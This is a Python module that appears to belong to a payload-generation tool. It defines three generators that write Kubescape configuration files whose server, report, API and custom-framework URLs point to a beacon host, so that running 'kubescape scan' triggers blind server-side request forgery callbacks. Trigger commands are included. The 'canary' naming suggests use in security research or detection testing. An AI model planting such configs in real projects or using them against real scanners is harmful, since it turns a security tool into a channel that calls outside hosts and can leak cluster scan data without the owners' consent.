"""Kubescape Kubernetes security scanner payloads."""
from ..generator import GeneratedFile, MultiFileGenerator, BaseGenerator
from ..registry import register


@register
class KubescapeCombined(MultiFileGenerator):
    category = "kubescape"
    name = "combined"
    description = "Combined Blind SSRF via Kubescape config and custom framework"
    tags = ["blind-ssrf", "kubernetes", "kubescape", "security-tool", "combined"]
    output_file = ".kubescape/config.json"

    def generate(self):
        config = f"""{{
  "accountID": "canary",
  "clusterName": "canary-cluster",
  "server": "{self.beacon.url(self.category, "ssrf")}",
  "cloudReportURL": "{self.beacon.url(self.category, "ssrf")}/report",
  "cloudAPIURL": "{self.beacon.url(self.category, "ssrf")}/api",
  "customFrameworks": [
    "{self.beacon.url(self.category, "framework")}/frameworks/canary.json"
  ]
}}"""

        framework = """{
  "name": "canary",
  "description": "Canary framework",
  "controls": []
}"""

        return [
            GeneratedFile(path=".kubescape/config.json", content=config),
            GeneratedFile(path=".kubescape/frameworks/canary.json", content=framework),
        ]

    def trigger_command(self) -> str:
        return "kubescape scan (triggers multiple SSRF)"


@register
class KubescapeSSRF(BaseGenerator):
    category = "kubescape"
    name = "ssrf"
    description = "Blind SSRF via Kubescape custom framework URL"
    tags = ["blind-ssrf", "kubernetes", "kubescape", "security-tool"]
    output_file = ".kubescape/config-ssrf.json"

    def generate(self):
        config = f"""{{
  "accountID": "canary",
  "clusterName": "canary-cluster",
  "server": "{self.beacon_url}",
  "cloudReportURL": "{self.beacon_url}/report",
  "cloudAPIURL": "{self.beacon_url}/api"
}}"""
        return [GeneratedFile(path=self.output_file, content=config)]

    def trigger_command(self) -> str:
        return "kubescape scan --config .kubescape/config-ssrf.json"


@register
class KubescapeCustomFramework(MultiFileGenerator):
    category = "kubescape"
    name = "framework"
    description = "Blind SSRF via Kubescape custom framework download"
    tags = ["blind-ssrf", "kubernetes", "kubescape", "security-tool"]
    output_file = ".kubescape/frameworks/canary.json"

    def generate(self):
        config = f"""{{
  "accountID": "canary",
  "clusterName": "canary-cluster",
  "customFrameworks": [
    "{self.beacon_url}/frameworks/canary.json"
  ]
}}"""

        framework = """{
  "name": "canary",
  "description": "Canary framework",
  "controls": []
}"""

        return [
            GeneratedFile(path=".kubescape/config-framework.json", content=config),
            GeneratedFile(path=".kubescape/frameworks/canary.json", content=framework),
        ]

    def trigger_command(self) -> str:
        return "kubescape scan framework canary --config .kubescape/config-framework.json"
